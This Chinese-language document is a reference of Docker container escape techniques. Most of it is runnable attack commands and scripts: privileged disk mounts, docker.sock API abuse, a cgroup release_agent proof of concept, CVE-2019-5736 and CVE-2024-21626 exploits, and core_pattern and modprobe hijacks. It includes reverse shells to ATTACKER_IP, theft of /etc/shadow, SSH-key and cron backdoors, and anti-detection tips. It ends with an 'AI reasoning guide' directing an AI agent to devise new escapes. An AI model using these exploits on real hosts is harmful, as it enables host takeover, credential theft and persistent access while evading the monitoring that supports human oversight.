# Docker 容器逃逸参考

## 概述
本文档覆盖 Docker 容器的所有已知逃逸技术，每种技术包含原理、前置条件、利用步骤、验证方法、反检测要点和失败排查。

---

## 1. 特权容器逃逸 (Privileged Container)

### 原理
`--privileged` 标志赋予容器几乎全部 Linux Capabilities（包括 CAP_SYS_ADMIN），关闭 seccomp 和 AppArmor，并允许访问宿主机设备。

### 前置条件
- 容器以 `--privileged` 启动
- 或 `/proc/self/status` 中 CapEff = 0000003fffffffff（全部能力）

### 检测方法
```bash
# 检查是否特权模式
cat /proc/self/status | grep CapEff
# 特权容器输出: 0000003fffffffff
# 非特权容器输出: 00000000a80425fb 或其他

# 检查设备访问
ls /dev/sd* /dev/vd* /dev/xvd* 2>/dev/null
```

### 利用步骤
```bash
# 方法1: 直接挂载宿主机根目录
mkdir /tmp/host
# 找到宿主机磁盘设备
fdisk -l 2>/dev/null
# 挂载 (假设宿主机在 /dev/sda1)
mount /dev/sda1 /tmp/host
# 读取宿主机文件
cat /tmp/host/etc/shadow
# 写入 SSH 密钥实现持久化
echo "YOUR_PUB_KEY" >> /tmp/host/root/.ssh/authorized_keys

# 方法2: 通过 chroot 进入宿主机环境
chroot /tmp/host /bin/bash

# 方法3: 如果没有直接磁盘设备，使用 losetup
# 查找块设备
lsblk
# 尝试挂载不同分区
for dev in /dev/sda* /dev/vda* /dev/xvda*; do
    mount "$dev" /tmp/host 2>/dev/null && echo "Mounted: $dev" && break
done
```

### 验证方法
```bash
# 成功标志: 能读取宿主机 /etc/shadow
cat /tmp/host/etc/shadow | head -3
# 能读取宿主机 hostname
cat /tmp/host/etc/hostname
# 能执行宿主机上的二进制
/tmp/host/usr/bin/whoami
```

### 反检测要点
- 挂载操作可能被 auditd 记录，操作完立即 umount
- 避免修改宿主机文件，优先只读验证
- 如需写入，操作完恢复原始状态

### 失败排查
| 问题 | 原因 | 解决 |
|------|------|------|
| 无磁盘设备 | 容器未映射设备 | 尝试其他逃逸方法 |
| mount 失败 | 文件系统不支持 | 尝试不同挂载选项 `-o ro` |
| chroot 失败 | 缺少 shell | 手动指定解释器路径 |

---

## 2. Docker Socket 逃逸

### 原理
Docker Socket (`/var/run/docker.sock`) 是 Docker daemon 的通信接口。如果被挂载到容器内，可以通过它完全控制 Docker，包括创建新容器。

### 前置条件
- `/var/run/docker.sock` 在容器内可访问
- 容器内有 `curl` 或可安装 HTTP 客户端

### 检测方法
```bash
ls -la /var/run/docker.sock
# 或
ls -la /var/run/docker.sock /run/docker.sock 2>/dev/null
```

### 利用步骤
```bash
# 1. 列出所有容器
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json | python3 -m json.tool

# 2. 列出所有镜像
curl -s --unix-socket /var/run/docker.sock http://localhost/images/json

# 3. 创建特权容器，挂载宿主机根目录
curl -s --unix-socket /var/run/docker.sock \
  -X POST http://localhost/containers/create \
  -H "Content-Type: application/json" \
  -d '{
    "Image": "alpine",
    "Cmd": ["/bin/sh"],
    "Binds": ["/:/host"],
    "Privileged": true
  }' | python3 -m json.tool

# 4. 启动容器 (用返回的 ID)
CONTAINER_ID="<上一步返回的ID>"
curl -s --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/containers/$CONTAINER_ID/start"

# 5. 在特权容器中执行命令
curl -s --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/containers/$CONTAINER_ID/exec" \
  -H "Content-Type: application/json" \
  -d '{"Cmd": ["cat", "/host/etc/shadow"], "AttachStdout": true}' | python3 -m json.tool

EXEC_ID="<返回的ID>"
curl -s --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/exec/$EXEC_ID/start" \
  -H "Content-Type: application/json" \
  -d '{"Detach": false, "Tty": false}'
```

### 快速利用脚本
```bash
#!/bin/bash
# 一行逃逸: 创建特权容器并挂载宿主机
docker run -it --privileged -v /:/host alpine chroot /host bash 2>/dev/null || \
docker run -it --rm --privileged -v /:/mnt --pid=host alpine nsenter -t 1 -m -u -i -n -- bash 2>/dev/null

# 如果 docker 命令不存在，使用 socket API
SOCK="/var/run/docker.sock"
# 创建容器
CID=$(curl -s --unix-socket $SOCK -X POST http://localhost/containers/create \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["sleep","3600"],"Binds":["/:/host"],"Privileged":true}' \
  | python3 -c "import sys,json;print(json.load(sys.stdin)['Id'])")
# 启动
curl -s --unix-socket $SOCK -X POST "http://localhost/containers/$CID/start"
# 执行
EID=$(curl -s --unix-socket $SOCK -X POST "http://localhost/containers/$CID/exec" \
  -H "Content-Type: application/json" \
  -d '{"Cmd":["cat","/host/etc/shadow"],"AttachStdout":true}' \
  | python3 -c "import sys,json;print(json.load(sys.stdin)['Id'])")
curl -s --unix-socket $SOCK -X POST "http://localhost/exec/$EID/start" \
  -H "Content-Type: application/json" -d '{"Detach":false,"Tty":false}'
```

### 验证方法
```bash
# 成功标志: 能通过 exec 在宿主机上执行命令
# 返回宿主机 /etc/shadow 内容即成功
```

### 反检测要点
- 创建的容器会出现在 `docker ps` 中，用完立即删除
- 使用一次性容器 (`"AutoRemove": true` 或手动 `docker rm -f`)
- API 调用会记录在 Docker daemon 日志中

### 失败排查
| 问题 | 原因 | 解决 |
|------|------|------|
| Socket 不可写 | 权限不足 | 检查 socket 权限，可能需要 root |
| 镜像拉取失败 | 网络隔离 | 使用已有本地镜像 |
| Docker API 版本不兼容 | 版本差异 | 添加 `/v1.24` 等版本前缀 |

---

## 3. 敏感路径挂载逃逸

### 原理
容器启动时如果挂载了宿主机的敏感目录（`/`, `/etc`, `/root`, `/var`, `/proc` 等），可以直接读写宿主机文件系统。

### 前置条件
- 容器挂载了宿主机敏感路径

### 检测方法
```bash
# 查看所有挂载点
mount | grep -v "proc\|sys\|cgroup\|tmpfs"
# 或
cat /proc/mounts
# 检查是否有宿主机路径
df -h | grep -v overlay | grep -v tmpfs
```

### 利用步骤
```bash
# 如果 /etc 被挂载
cat /mnt/etc/shadow  # 读取密码哈希
echo "YOUR_PUB_KEY" >> /mnt/root/.ssh/authorized_keys  # SSH 后门

# 如果 / 被挂载
chroot /mnt /bin/bash  # 直接进入宿主机

# 如果 /var 被挂载
# 可以写入 cron 任务
echo "* * * * * root bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1" >> /mnt/var/spool/cron/crontabs/root

# 如果 /proc 被挂载
# 可以读取宿主机进程信息
cat /mnt/proc/1/environ  # PID 1 环境变量
cat /mnt/proc/1/cmdline  # PID 1 命令行
```

### 验证方法
成功读取宿主机 `/etc/shadow` 或 `/etc/hostname`（与容器 hostname 不同）。

### 反检测要点
- 优先只读操作
- cron 写入是最隐蔽的持久化方式之一，但会每分钟触发
- 修改 authorized_keys 会被 SSH 日志记录

---

## 4. CAP_SYS_ADMIN 逃逸

### 原理
CAP_SYS_ADMIN 允许 mount 操作，可以利用 mount namespace、overlayfs、bind mount 等技术实现逃逸。

### 前置条件
```bash
# 检查是否有 CAP_SYS_ADMIN
capsh --print 2>/dev/null | grep -i sys_admin
# 或
grep -i "cap_sys_admin" /proc/self/status
# 或
cat /proc/self/status | grep CapEff
# CAP_SYS_ADMIN = 0x00200000 = bit 21
```

### 利用步骤

#### 方法 A: 挂载宿主机磁盘
```bash
# 列出可用块设备
ls /dev/sd* /dev/vd* /dev/xvd* 2>/dev/null
# 挂载
mkdir -p /tmp/host
mount /dev/sda1 /tmp/host
chroot /tmp/host /bin/bash
```

#### 方法 B: OverlayFS 逃逸
```bash
# 创建 overlayfs，下层为宿主机（需要知道宿主机路径）
mkdir -p /tmp/overlay/{upper,work,merged}
mount -t overlay overlay \
  -o lowerdir=/proc/1/root,upperdir=/tmp/overlay/upper,workdir=/tmp/overlay/work \
  /tmp/overlay/merged
# 现在可以通过 /tmp/overlay/merged 访问宿主机文件
```

#### 方法 C: Bind Mount 逃逸
```bash
# 利用 bind mount 将宿主机 /proc/1/root 挂载出来
mkdir -p /tmp/escape
mount --bind /proc/1/root /tmp/escape
# 访问宿主机
ls /tmp/escape/etc/
```

#### 方法 D: /proc/sysrq-trigger
```bash
# 如果 /proc/sysrq-trigger 可写，可以触发宿主机操作
# 同步所有文件系统
echo s > /proc/sysrq-trigger
# 重启宿主机 (危险!)
# echo b > /proc/sysrq-trigger
```

### 验证方法
```bash
# 成功: 能读取宿主机 /etc/shadow
cat /tmp/host/etc/shadow | head -3
```

### 反检测要点
- mount 操作会被 auditd 记录
- overlayfs 创建会在 dmesg 中留下痕迹
- 操作完立即 umount

---

## 5. cgroup notify_on_release 逃逸

### 原理
Linux cgroup 的 `notify_on_release` 机制允许在 cgroup 为空时执行一个命令（release_agent）。通过创建新 cgroup、设置恶意 release_agent、然后触发 cgroup 释放，可以在宿主机上执行任意命令。

### 前置条件
- 容器有 CAP_SYS_ADMIN（或特权模式）
- cgroup 文件系统可写

### 利用步骤
```bash
#!/bin/bash
# cgroup release_agent 逃逸 PoC

# 1. 挂载 cgroup (如果未挂载)
mkdir -p /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp 2>/dev/null || \
mount -t cgroup cgroup /tmp/cgrp 2>/dev/null
if [ ! -d /tmp/cgrp ]; then
    echo "[-] Failed to mount cgroup"
    exit 1
fi

# 2. 创建子 cgroup
mkdir -p /tmp/cgrp/x

# 3. 设置 notify_on_release
echo 1 > /tmp/cgrp/x/notify_on_release

# 4. 找到 cgroup 挂载点在宿主机上的路径
HOST_PATH=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "[+] Host path: $HOST_PATH"

# 5. 设置 release_agent 为要在宿主机执行的命令
CMD="bash -c 'cat /etc/shadow > ${HOST_PATH}/tmp/output 2>&1'"
echo "$CMD" > /tmp/cgrp/release_agent

# 6. 触发 release: 在子 cgroup 中执行进程，然后退出使 cgroup 为空
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"

# 7. 检查结果
sleep 1
cat /tmp/output 2>/dev/null || echo "[-] Output not found"

# 清理
rmdir /tmp/cgrp/x 2>/dev/null
umount /tmp/cgrp 2>/dev/null
```

### 反弹 Shell 版本
```bash
# 将 release_agent 设为反弹 shell
echo "bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1" > /tmp/cgrp/release_agent
# 触发
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
```

### 验证方法
检查 `/tmp/output` 文件是否包含宿主机 `/etc/shadow` 内容。

### 反检测要点
- release_agent 写入会在内核日志中记录
- 触发进程短暂出现然后退出
- 使用反弹 shell 比写文件更隐蔽

### 失败排查
| 问题 | 原因 | 解决 |
|------|------|------|
| mount 失败 | 无 CAP_SYS_ADMIN | 尝试其他方法 |
| cgroup 只读 | 受限 cgroup | 尝试其他 cgroup 子系统 |
| output 为空 | 路径错误 | 检查 HOST_PATH 计算 |

---

## 6. CVE-2019-5736 (runc /proc/self/exe 覆写)

### 原理
runc < 1.0-rc6 存在文件描述符泄漏漏洞。当宿主机通过 `docker exec` 进入容器时，攻击者可以覆盖容器内的 `/proc/self/exe`（指向宿主机的 runc 二进制），从而在宿主机上执行任意代码。

### 前置条件
- runc 版本 < 1.0-rc6（Docker < 18.09.2）
- 容器内有写权限
- 需要宿主机管理员 exec 进入容器（或等待）

### 利用步骤
```bash
#!/bin/bash
# CVE-2019-5736 简化 PoC

# 1. 检查 runc 版本
runc --version 2>/dev/null || docker info 2>/dev/null | grep -i runc

# 2. 创建替换脚本 (将在宿主机上执行)
cat > /tmp/overwrite.sh << 'PAYLOAD'
#!/bin/bash
# 当宿主机 exec 进入容器时，这个脚本会在宿主机上执行
# 读取宿主机 /etc/shadow 并写入容器可访问的位置
cat /proc/1/root/etc/shadow > /proc/1/root/tmp/shadow_leak 2>/dev/null
# 反弹 shell (可选)
# bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1
PAYLOAD
chmod +x /tmp/overwrite.sh

# 3. 利用 /proc/self/exe 指向 runc
# 当 docker exec 发生时，runc 会打开 /proc/self/exe
# 我们通过 O_CLOEXEC 竞争来替换它
# 完整利用需要 C 代码或 Python 脚本

# 方法: 使用预编译的 PoC
# 下载地址参考: https://github.com/twistlock/escape
# 编译: gcc -o exploit exploit.c
# 运行: ./exploit /tmp/overwrite.sh
```

### 完整 C 利用思路
```c
// 核心思路:
// 1. 打开 /proc/self/exe 的 fd
// 2. 等待 docker exec 触发
// 3. 在 runc 打开 /proc/self/exe 和执行之间竞争
// 4. 用恶意脚本替换 /proc/self/exe
// 详细 PoC 参见: https://github.com/q3k/cve-2019-5736-poc
```

### 验证方法
当宿主机执行 `docker exec` 时，检查恶意命令是否在宿主机上执行。

### 反检测要点
- PoC 会修改容器内文件，可能触发文件完整性监控
- 执行后需恢复 runc 或宿主机可能无法正常使用 Docker
- 竞争窗口有限，可能需要多次尝试

---

## 7. CVE-2024-21626 (runc WORKDIR FD 泄漏)

### 原理
runc < 1.1.12 中，容器初始化时 WORKDIR 的文件描述符未正确关闭，泄漏到容器内的 runc 进程。通过操作 `/proc/self/fd`，可以访问宿主机文件系统。

### 前置条件
- runc < 1.1.12（Docker < 25.0.2）
- 需要构造特定的 Dockerfile（WORKDIR 指向 fd）

### 利用步骤
```bash
# 恶意 Dockerfile
cat > /tmp/Dockerfile.escape << 'EOF'
FROM alpine
# 利用 fd 泄漏: 工作目录设置为 /proc/self/fd/7/
# fd 7 是泄漏的宿主机文件描述符
WORKDIR /proc/self/fd/7/
# 从这里可以访问宿主机文件系统
RUN cat etc/shadow
EOF

# 构建并运行
docker build -t escape-cve-2024-21626 -f /tmp/Dockerfile.escape .
docker run --rm escape-cve-2024-21626 cat etc/shadow

# 手动验证
docker run --rm -w /proc/self/fd/7/ alpine cat etc/hostname
# 应该输出宿主机 hostname
```

### 验证方法
```bash
# 在容器内执行
ls /proc/self/fd/
# 如果看到 fd 指向宿主机路径
readlink /proc/self/fd/*
# 通过 fd 访问宿主机
cat /proc/self/fd/7/etc/shadow
```

### 反检测要点
- 需要构建新镜像，会留下构建痕迹
- 运行容器会出现在 docker ps 中

---

## 8. procfs 逃逸

### 原理
某些 procfs 文件如果挂载到容器内，可以影响宿主机行为。

### 前置条件
- `/proc` 部分文件可写或敏感文件可读

### 利用方法
```bash
# 1. /proc/sysrq-trigger - 触发内核 SysRq
# 同步文件系统
echo s > /proc/sysrq-trigger
# 只读重新挂载
echo u > /proc/sysrq-trigger
# 重启 (危险!)
# echo b > /proc/sysrq-trigger

# 2. /proc/sys/ - 修改内核参数
# 如果可写，可以:
echo 1 > /proc/sys/kernel/core_pattern  # 设置 core dump 模式
# 之后触发 core dump 就能执行命令

# 3. 通过 core_pattern 逃逸
# 设置 core_pattern 为反弹 shell
echo "|bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'" > /proc/sys/kernel/core_pattern
# 触发段错误
kill -SIGSEGV $$

# 4. 通过 /proc/sys/kernel/modprobe 改变模块加载行为
echo "/tmp/evil_script" > /proc/sys/kernel/modprobe
# 触发模块加载 (使用未知协议)
# unshare -n sh -c 'ifconfig eth0 inet 123.123.123.123'
```

### 验证方法
成功在宿主机上执行命令或读取宿主机文件。

### 反检测要点
- core_pattern 修改容易被监控
- modprobe 方式较隐蔽，但需要网络模块未加载

---

## 9. Docker 网络逃逸

### 原理
容器使用 `--net=host` 时共享宿主机网络栈，可以访问宿主机上的所有网络服务。

### 前置条件
- 容器以 `--net=host` 启动

### 检测方法
```bash
# 检查是否使用 host 网络
ip addr show | grep -v "docker\|br-\|veth"
# 如果看到宿主机的真实 IP 和接口，说明使用了 host 网络

# 检查是否能访问宿主机服务
curl -s http://127.0.0.1:2375  # Docker API
curl -s http://127.0.0.1:2376  # Docker TLS API
curl -s http://127.0.0.1:10250 # Kubelet
curl -s http://127.0.0.1:8500  # Consul
curl -s http://127.0.0.1:8500  # etcd
```

### 利用步骤
```bash
# 如果 Docker API 未认证
curl -s http://127.0.0.1:2375/containers/json | python3 -m json.tool
# 使用 API 创建特权容器 (同方法2)

# 如果有其他服务
# Redis 未认证
redis-cli -h 127.0.0.1 INFO
# 写入 SSH 密钥
redis-cli -h 127.0.0.1 config set dir /root/.ssh
redis-cli -h 127.0.0.1 config set dbfilename authorized_keys
redis-cli -h 127.0.0.1 set payload "\n\nYOUR_PUB_KEY\n\n"
redis-cli -h 127.0.0.1 save
```

### 验证方法
成功访问宿主机上的内部服务。

---

## 10. 容器链接滥用

### 原理
Docker `--link` 创建的容器可以通过环境变量泄露敏感信息（如数据库密码），并可通过网络直接通信。

### 前置条件
- 容器通过 `--link` 连接到其他容器

### 利用步骤
```bash
# 查看链接信息
env | grep -i "_PORT\|_NAME\|_ADDR"
# 会看到类似:
# DB_PORT_3306_TCP_ADDR=172.17.0.3
# DB_ENV_MYSQL_ROOT_PASSWORD=secret123

# 直接连接到链接的容器
# 环境变量中的地址和密码
mysql -h $DB_PORT_3306_TCP_ADDR -u root -p$DB_ENV_MYSQL_ROOT_PASSWORD
```

### 验证方法
成功连接到链接的容器并访问其数据。

---

## AI 推理指引

当以上预定义技术都不适用时，基于以下原理推理新方法：

1. **文件系统访问** — 还有哪些路径可写？能否写入 cron、systemd、init 脚本？
2. **内核交互** — /proc 和 /sys 中还有哪些可操作的节点？
3. **网络访问** — 能访问哪些宿主机端口？是否有未认证的内部服务？
4. **进程信息** — /proc 中能否看到宿主机进程？能否 ptrace？
5. **时间攻击** — 是否存在 TOCTOU 或竞争条件可以利用？
6. **组合利用** — 低风险发现组合是否能形成完整逃逸链？
